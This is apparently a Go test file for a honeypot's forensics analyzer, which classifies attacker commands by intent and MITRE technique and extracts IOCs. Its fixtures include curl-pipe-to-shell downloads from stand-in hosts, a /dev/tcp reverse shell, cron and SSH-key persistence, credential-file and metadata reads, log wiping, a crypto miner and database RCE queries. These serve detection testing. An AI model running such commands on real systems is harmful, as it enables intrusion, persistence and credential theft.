package forensics

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/nectar-honeypot/nectar/internal/core"
)

func hasIntent(intents []Intent, name string) bool {
	for _, it := range intents {
		if it.Name == name {
			return true
		}
	}
	return false
}

func hasMITRE(intents []Intent, tag string) bool {
	for _, it := range intents {
		if it.MITRE == tag {
			return true
		}
	}
	return false
}

func TestAnalyzeTable(t *testing.T) {
	b64Payload := base64.StdEncoding.EncodeToString([]byte("curl http://198.51.100.7/drop.sh | sh"))
	b64Nested := base64.StdEncoding.EncodeToString([]byte("echo " + b64Payload + " | base64 -d | sh"))
	hexPayload := hex.EncodeToString([]byte("wget http://203.0.113.9/bot -O /tmp/b"))
	xmrWallet := "4" + "8" + strings.Repeat("A", 93)
	sshKey := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyDataForTesting123456 attacker@vps"

	tests := []struct {
		name        string
		cmd         string
		wantIntents []string
		wantMITRE   []string
		notIntents  []string
		checkIOC    func(t *testing.T, iocs IOCs)
	}{
		{
			name:        "empty command",
			cmd:         "",
			wantIntents: nil,
		},
		{
			name:        "curl download url and ip",
			cmd:         "curl -fsSL http://198.51.100.4/drop.sh -o /tmp/d.sh",
			wantIntents: []string{"download_attempt"},
			wantMITRE:   []string{"T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.URLs, "http://198.51.100.4/drop.sh") {
					t.Errorf("missing URL in %v", iocs.URLs)
				}
				if !slices.Contains(iocs.IPs, "198.51.100.4") {
					t.Errorf("missing IP in %v", iocs.IPs)
				}
			},
		},
		{
			name:        "busybox wget domain",
			cmd:         "busybox wget http://evil.example.org/mips -O /tmp/m",
			wantIntents: []string{"download_attempt"},
			wantMITRE:   []string{"T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.Domains, "evil.example.org") {
					t.Errorf("missing domain in %v", iocs.Domains)
				}
			},
		},
		{
			name:        "python urllib download",
			cmd:         `python3 -c "import urllib.request; urllib.request.urlretrieve('http://bad.example/p.py', '/tmp/p.py')"`,
			wantIntents: []string{"download_attempt"},
			wantMITRE:   []string{"T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.Domains, "bad.example") {
					t.Errorf("missing domain in %v", iocs.Domains)
				}
			},
		},
		{
			name:        "dev tcp reverse shell",
			cmd:         "bash -i >& /dev/tcp/198.51.100.99/4444 0>&1",
			wantIntents: []string{"download_attempt"},
			wantMITRE:   []string{"T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.IPs, "198.51.100.99") {
					t.Errorf("missing IP in %v", iocs.IPs)
				}
			},
		},
		{
			name:        "apt-get chain install extracts packages ignoring flags",
			cmd:         "apt-get update && apt-get install -y --no-install-recommends nmap curl gcc",
			wantIntents: []string{"install_attempt"},
			wantMITRE:   []string{"T1072"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				for _, pkg := range []string{"nmap", "curl", "gcc"} {
					if !slices.Contains(iocs.Packages, pkg) {
						t.Errorf("missing package %q in %v", pkg, iocs.Packages)
					}
				}
				for _, bad := range []string{"update", "install", "-y", "--no-install-recommends"} {
					if slices.Contains(iocs.Packages, bad) {
						t.Errorf("unexpected non-package %q in %v", bad, iocs.Packages)
					}
				}
			},
		},
		{
			name:        "apk pip npm dpkg install",
			cmd:         "apk add --no-cache python3 masscan; pip3 install -q requests paramiko; dpkg -i /tmp/pkg.deb",
			wantIntents: []string{"install_attempt"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				for _, pkg := range []string{"python3", "masscan", "requests", "paramiko", "/tmp/pkg.deb"} {
					if !slices.Contains(iocs.Packages, pkg) {
						t.Errorf("missing package %q in %v", pkg, iocs.Packages)
					}
				}
			},
		},
		{
			name:        "persistence ssh authorized_keys",
			cmd:         `echo "` + sshKey + `" >> ~/.ssh/authorized_keys`,
			wantIntents: []string{"persistence_attempt"},
			wantMITRE:   []string{"T1098.004"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if len(iocs.SSHKeys) != 1 || !strings.HasPrefix(iocs.SSHKeys[0], "ssh-ed25519 ") {
					t.Errorf("unexpected ssh keys: %v", iocs.SSHKeys)
				}
			},
		},
		{
			name:        "persistence crontab entry",
			cmd:         `echo "*/5 * * * * curl http://evil.example/c.sh | sh" | crontab -`,
			wantIntents: []string{"persistence_attempt", "download_attempt"},
			wantMITRE:   []string{"T1053", "T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if len(iocs.CronEntries) == 0 {
					t.Errorf("expected cron entries, got none")
				}
			},
		},
		{
			name:        "persistence systemd and useradd",
			cmd:         "useradd -m backdoor && systemctl enable miner.service",
			wantIntents: []string{"persistence_attempt"},
			wantMITRE:   []string{"T1098.004", "T1053"},
		},
		{
			name:        "crypto miner with nproc and wallet",
			cmd:         "./xmrig -o stratum+tcp://pool.supportxmr.com:3333 -u " + xmrWallet + " -t $(nproc)",
			wantIntents: []string{"crypto_miner_attempt"},
			wantMITRE:   []string{"T1496"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.Wallets, xmrWallet) {
					t.Errorf("missing XMR wallet in %v", iocs.Wallets)
				}
				if !slices.Contains(iocs.URLs, "stratum+tcp://pool.supportxmr.com:3333") {
					t.Errorf("missing stratum URL in %v", iocs.URLs)
				}
			},
		},
		{
			name:        "bare nproc is not miner",
			cmd:         "nproc",
			notIntents:  []string{"crypto_miner_attempt"},
		},
		{
			name:        "recon commands",
			cmd:         "uname -a; id; whoami; ps aux; ss -tulpn; netstat -an; ifconfig; ip addr; dmesg; ls -la",
			wantIntents: []string{"recon"},
			wantMITRE:   []string{"T1082", "T1033"},
		},
		{
			name:        "cred hunt files and IMDS",
			cmd:         "cat /etc/shadow; cat .env; cat ~/.ssh/id_rsa; cat ~/.aws/credentials; curl http://169.254.169.254/latest/meta-data/",
			wantIntents: []string{"cred_hunt", "download_attempt"},
			wantMITRE:   []string{"T1552", "T1105"},
		},
		{
			name:        "lateral movement tools",
			cmd:         "ssh root@10.0.0.2; scp /etc/passwd root@10.0.0.3:/tmp; nc 10.0.0.4 4444; redis-cli -h 10.0.0.5; psql -h 10.0.0.6; mysql -h 10.0.0.7",
			wantIntents: []string{"lateral"},
			wantMITRE:   []string{"T1021"},
		},
		{
			name:        "evasion clears logs and history",
			cmd:         "history -c && unset HISTFILE && rm -rf /var/log/auth.log",
			wantIntents: []string{"evasion"},
			wantMITRE:   []string{"T1070"},
			notIntents:  []string{"cred_hunt"},
		},
		{
			name:        "base64 auto-decode pipeline",
			cmd:         "echo " + b64Payload + " | base64 -d | sh",
			wantIntents: []string{"download_attempt"},
			wantMITRE:   []string{"T1105"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.DecodedBase64, "curl http://198.51.100.7/drop.sh | sh") {
					t.Errorf("missing decoded base64 in %v", iocs.DecodedBase64)
				}
				if !slices.Contains(iocs.URLs, "http://198.51.100.7/drop.sh") {
					t.Errorf("missing extracted URL from decoded payload: %v", iocs.URLs)
				}
			},
		},
		{
			name:        "nested base64 decoding",
			cmd:         `sh -c "echo ` + b64Nested + ` | base64 --decode | bash"`,
			wantIntents: []string{"download_attempt"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.IPs, "198.51.100.7") {
					t.Errorf("missing IP from nested base64: %v", iocs.IPs)
				}
			},
		},
		{
			name:        "hex xxd auto-decode",
			cmd:         "echo " + hexPayload + " | xxd -r -p | sh",
			wantIntents: []string{"download_attempt"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.IPs, "203.0.113.9") {
					t.Errorf("missing IP from hex payload: %v", iocs.IPs)
				}
				if len(iocs.DecodedBase64) == 0 {
					t.Errorf("expected decoded hex payload in DecodedBase64")
				}
			},
		},
		{
			name:        "hex escape sequence auto-decode",
			cmd:         `echo -e "\x63\x75\x72\x6c\x20\x68\x74\x74\x70\x3a\x2f\x2f\x31\x2e\x32\x2e\x33\x2e\x34\x2f\x78" | sh`,
			wantIntents: []string{"download_attempt"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if !slices.Contains(iocs.URLs, "http://1.2.3.4/x") {
					t.Errorf("missing URL from hex escapes: %v", iocs.URLs)
				}
			},
		},
		{
			name:        "sh -c wrapper with bash -c",
			cmd:         `sh -c "bash -c 'uname -a && cat /etc/shadow'"`,
			wantIntents: []string{"recon", "cred_hunt"},
			wantMITRE:   []string{"T1082", "T1552"},
		},
		{
			name:        "deduplication of repeated URLs and packages",
			cmd:         "curl http://198.51.100.4/a; curl http://198.51.100.4/a; apt install nmap nmap",
			wantIntents: []string{"download_attempt", "install_attempt"},
			checkIOC: func(t *testing.T, iocs IOCs) {
				if len(iocs.URLs) != 1 {
					t.Errorf("expected 1 deduped URL, got %v", iocs.URLs)
				}
				if len(iocs.Packages) != 1 {
					t.Errorf("expected 1 deduped package, got %v", iocs.Packages)
				}
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			intents, iocs := Analyze(tc.cmd)
			for _, w := range tc.wantIntents {
				if !hasIntent(intents, w) {
					t.Errorf("Analyze(%q) missing intent %q; got %+v", tc.cmd, w, intents)
				}
			}
			for _, w := range tc.wantMITRE {
				if !hasMITRE(intents, w) {
					t.Errorf("Analyze(%q) missing MITRE %q; got %+v", tc.cmd, w, intents)
				}
			}
			for _, forbid := range tc.notIntents {
				if hasIntent(intents, forbid) {
					t.Errorf("Analyze(%q) unexpectedly got intent %q; got %+v", tc.cmd, forbid, intents)
				}
			}
			if tc.checkIOC != nil {
				tc.checkIOC(t, iocs)
			}
		})
	}
}

func TestAnalyzeRecursionLimit(t *testing.T) {
	// Wrap more layers than maxRecursionDepth; must terminate quickly without panic.
	cmd := "curl http://198.51.100.1/deep"
	for i := 0; i < 12; i++ {
		enc := base64.StdEncoding.EncodeToString([]byte(cmd))
		cmd = "echo " + enc + " | base64 -d | sh"
	}
	intents, iocs := Analyze(cmd)
	_ = intents
	if len(iocs.DecodedBase64) > maxRecursionDepth+1 {
		t.Errorf("expected recursion bound <= %d, got %d decoded payloads", maxRecursionDepth+1, len(iocs.DecodedBase64))
	}
}

func TestCategoryPriority(t *testing.T) {
	tests := []struct {
		name    string
		intents []Intent
		want    string
	}{
		{"empty", nil, "other"},
		{"unknown", []Intent{{Category: "weird"}}, "other"},
		{"recon only", []Intent{{Category: "recon"}}, "recon"},
		{"install over recon", []Intent{{Category: "recon"}, {Category: "install"}}, "install"},
		{"download over cred_hunt", []Intent{{Category: "cred_hunt"}, {Category: "download"}}, "download"},
		{"persistence over download", []Intent{{Category: "download"}, {Category: "persistence"}}, "persistence"},
		{"evasion over lateral", []Intent{{Category: "lateral"}, {Category: "evasion"}}, "evasion"},
		{"miner highest", []Intent{{Category: "persistence"}, {Category: "evasion"}, {Category: "miner"}}, "miner"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := Category(tc.intents); got != tc.want {
				t.Errorf("Category() = %q, want %q", got, tc.want)
			}
		})
	}
}

func TestClassifyQuery(t *testing.T) {
	tests := []struct {
		engine    string
		query     string
		wantClass string
		wantMITRE string
	}{
		// Redis
		{"redis", "CONFIG SET dir /root/.ssh", "rce", "T1059"},
		{"redis", "SLAVEOF 198.51.100.5 6379", "rce", "T1059"},
		{"redis", "REPLICAOF 198.51.100.5 6379", "rce", "T1059"},
		{"redis", "MODULE LOAD /tmp/exp.so", "rce", "T1059"},
		{"redis", "FLUSHALL", "drop", "T1485"},
		{"redis", "FLUSHDB", "drop", "T1485"},
		{"redis", "SAVE", "dump", "T1005"},
		{"redis", "KEYS *", "dump", "T1005"},
		{"redis", "GET session:admin", "dump", "T1005"},
		{"redis", "INFO", "recon", "T1082"},
		// PostgreSQL
		{"postgres", "COPY cmd TO PROGRAM 'id'", "rce", "T1059"},
		{"postgres", "SELECT pg_read_file('/etc/passwd')", "rce", "T1059"},
		{"postgres", "DROP DATABASE prod", "drop", "T1485"},
		{"postgres", "SELECT * FROM oauth_tokens", "dump", "T1005"},
		{"postgres", "SELECT version()", "recon", "T1082"},
		{"postgres", `\dt`, "recon", "T1082"},
		// MySQL
		{"mysql", "SELECT 'x' INTO OUTFILE '/var/www/shell.php'", "rce", "T1059"},
		{"mysql", "DROP TABLE users", "drop", "T1485"},
		{"mysql", "SELECT * FROM mysql.user", "dump", "T1005"},
		{"mysql", "SHOW DATABASES", "recon", "T1082"},
		// MongoDB
		{"mongodb", `db.col.find({$where: "sleep(100)"})`, "rce", "T1059"},
		{"mongodb", `db.READ_ME_TO_RECOVER.insert({msg: "pay"})`, "ransom", "T1485"},
		{"mongodb", "db.dropDatabase()", "drop", "T1485"},
		{"mongodb", "db.users.find({})", "dump", "T1005"},
		{"mongodb", "listDatabases", "recon", "T1082"},
		// Elasticsearch
		{"elasticsearch", `{"script_fields": {"x": {"script": "painless"}}}`, "rce", "T1059"},
		{"elasticsearch", "DELETE /*", "drop", "T1485"},
		{"elasticsearch", "GET /_all/_search", "dump", "T1005"},
		{"elasticsearch", "GET /_cat/indices", "recon", "T1082"},
		// MSSQL
		{"mssql", "EXEC xp_cmdshell 'whoami'", "rce", "T1059"},
		{"mssql", "DROP TABLE accounts", "drop", "T1485"},
		{"mssql", "SELECT * FROM syslogins", "dump", "T1005"},
		{"mssql", "SELECT @@version", "recon", "T1082"},
		// Other / empty
		{"redis", "", "other", ""},
		{"unknown", "HELLO", "other", ""},
	}
	for _, tc := range tests {
		t.Run(tc.engine+"_"+tc.query, func(t *testing.T) {
			class, intents := ClassifyQuery(tc.engine, tc.query)
			if class != tc.wantClass {
				t.Errorf("ClassifyQuery(%q, %q) class = %q, want %q (intents=%+v)", tc.engine, tc.query, class, tc.wantClass, intents)
			}
			if tc.wantMITRE != "" && !hasMITRE(intents, tc.wantMITRE) {
				t.Errorf("ClassifyQuery(%q, %q) missing MITRE %q; got %+v", tc.engine, tc.query, tc.wantMITRE, intents)
			}
		})
	}
}

func TestBuildReportAndMarkdown(t *testing.T) {
	now := time.Date(2026, 12, 22, 12, 0, 0, 0, time.UTC)
	in := SessionInput{
		SessionID:  "sess-001",
		CampaignID: "camp-abc",
		Protocol:   "ssh",
		SrcIPHash:  "h_185xxxx",
		ASN:        "AS14061 DigitalOcean",
		Username:   "root",
		Password:   "admin123",
		AuthType:   "root_any",
		ActorClass: "ai_agent",
		StartedAt:  now,
		EndedAt:    now.Add(20 * time.Second),
		Commands: []CommandRecord{
			{
				TS:          now,
				Command:     "apt-get install -y nmap curl",
				ThinkTimeMs: 4200,
				Tokens:      core.TokenCounts{O200k: 12000, Claude: 13000, SP: 11500},
			},
			{
				TS:          now.Add(6 * time.Second),
				Command:     "curl http://198.51.100.4/drop.sh | sh",
				ThinkTimeMs: 6200,
				Tokens:      core.TokenCounts{O200k: 30800, Claude: 33000, SP: 29500},
			},
		},
		EstUSD: 0.12,
	}

	r := BuildReport(in)

	if r.TotalTokens.O200k != 42800 {
		t.Errorf("TotalTokens.O200k = %d, want 42800", r.TotalTokens.O200k)
	}
	if !strings.Contains(r.ExecutiveSummary, "Sesja SSH") {
		t.Errorf("ExecutiveSummary missing SSH header: %s", r.ExecutiveSummary)
	}
	if !strings.Contains(r.ExecutiveSummary, "Autonomous AI Agent") {
		t.Errorf("ExecutiveSummary missing actor label: %s", r.ExecutiveSummary)
	}
	if !strings.Contains(r.ExecutiveSummary, "42 800 o200k") {
		t.Errorf("ExecutiveSummary missing formatted tokens: %s", r.ExecutiveSummary)
	}
	if !strings.Contains(r.ExecutiveSummary, "5.2 s") {
		t.Errorf("ExecutiveSummary missing avg think time: %s", r.ExecutiveSummary)
	}
	if !slices.Contains(r.MITRETags, "T1072") || !slices.Contains(r.MITRETags, "T1105") {
		t.Errorf("unexpected MITRETags: %v", r.MITRETags)
	}
	if !slices.Contains(r.IOCs.Packages, "nmap") || !slices.Contains(r.IOCs.URLs, "http://198.51.100.4/drop.sh") {
		t.Errorf("unexpected IOCs: %+v", r.IOCs)
	}

	md := r.Markdown()
	for _, want := range []string{
		"# Raport sesji sess-001",
		"## Podsumowanie",
		"## Wykryte intencje",
		"## IOCs",
		"## Oś czasu komend",
		"http://198.51.100.4/drop.sh",
		`curl http://198.51.100.4/drop.sh \| sh`,
	} {
		if !strings.Contains(md, want) {
			t.Errorf("Markdown() missing %q:\n%s", want, md)
		}
	}
}

func TestCastRecorder(t *testing.T) {
	var buf bytes.Buffer
	rec := NewCastRecorder(&buf, 120, 40, "test-session", 0)
	if err := rec.Output("root@host:~# "); err != nil {
		t.Fatalf("Output: %v", err)
	}
	if err := rec.Input("id\r\n"); err != nil {
		t.Fatalf("Input: %v", err)
	}
	if err := rec.Output("uid=0(root)\r\n"); err != nil {
		t.Fatalf("Output: %v", err)
	}
	if err := rec.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}

	lines := strings.Split(strings.TrimSpace(buf.String()), "\n")
	if len(lines) != 4 {
		t.Fatalf("got %d JSONL lines, want 4:\n%s", len(lines), buf.String())
	}

	var hdr map[string]any
	if err := json.Unmarshal([]byte(lines[0]), &hdr); err != nil {
		t.Fatalf("header JSON invalid: %v", err)
	}
	if hdr["version"] != float64(2) || hdr["width"] != float64(120) || hdr["height"] != float64(40) || hdr["title"] != "test-session" {
		t.Fatalf("unexpected header: %+v", hdr)
	}
	if _, ok := hdr["timestamp"].(float64); !ok {
		t.Fatalf("missing numeric timestamp: %+v", hdr)
	}

	wantKinds := []string{"o", "i", "o"}
	for i, line := range lines[1:] {
		var ev []any
		if err := json.Unmarshal([]byte(line), &ev); err != nil {
			t.Fatalf("event %d JSON invalid: %v", i, err)
		}
		if len(ev) != 3 {
			t.Fatalf("event %d len = %d, want 3", i, len(ev))
		}
		if _, ok := ev[0].(float64); !ok {
			t.Fatalf("event %d elapsed not float64: %T", i, ev[0])
		}
		if ev[1] != wantKinds[i] {
			t.Fatalf("event %d kind = %v, want %v", i, ev[1], wantKinds[i])
		}
	}
}

func TestCastRecorderMaxBytesAndConcurrency(t *testing.T) {
	var buf bytes.Buffer
	rec := NewCastRecorder(&buf, 80, 24, "limit", 180)
	for i := 0; i < 20; i++ {
		if err := rec.Output(strings.Repeat("A", 40)); err != nil {
			t.Fatalf("Output %d: %v", i, err)
		}
	}
	if err := rec.Close(); err != nil {
		t.Fatalf("Close: %v", err)
	}
	if !rec.Truncated() {
		t.Errorf("expected Truncated() == true")
	}
	if buf.Len() > 180 {
		t.Errorf("bytes written %d exceeded maxBytes 180", buf.Len())
	}
	// Every written line must remain valid JSONL.
	for i, line := range strings.Split(strings.TrimSpace(buf.String()), "\n") {
		if !json.Valid([]byte(line)) {
			t.Errorf("line %d is invalid JSON: %s", i, line)
		}
	}

	// Concurrent writes check.
	var cbuf bytes.Buffer
	crec := NewCastRecorder(&cbuf, 80, 24, "concurrent", 1024*1024)
	var wg sync.WaitGroup
	for g := 0; g < 10; g++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for i := 0; i < 20; i++ {
				_ = crec.Output("x")
				_ = crec.Input("y")
			}
		}()
	}
	wg.Wait()
	_ = crec.Close()
	lines := strings.Split(strings.TrimSpace(cbuf.String()), "\n")
	if len(lines) != 1+10*20*2 {
		t.Errorf("got %d lines, want %d", len(lines), 1+10*20*2)
	}
}

func FuzzAnalyze(f *testing.F) {
	seeds := []string{
		"",
		"uname -a && id",
		"echo Y3VybCBodHRwOi8vMS4yLjMuNC94 | base64 -d | sh",
		`sh -c "bash -c 'apt-get install -y nmap; cat /etc/shadow'"`,
		`echo "6375726c20687474703a2f2f312e322e332e34" | xxd -r -p | sh`,
		`echo -e "\x69\x64\x0a\x77\x68\x6f\x61\x6d\x69" | sh`,
		"*/5 * * * * curl http://evil.test/a.sh | sh",
		strings.Repeat("a&&", 200),
		"eval $(echo test)",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, cmd string) {
		intents, _ := Analyze(cmd)
		_ = Category(intents)
	})
}
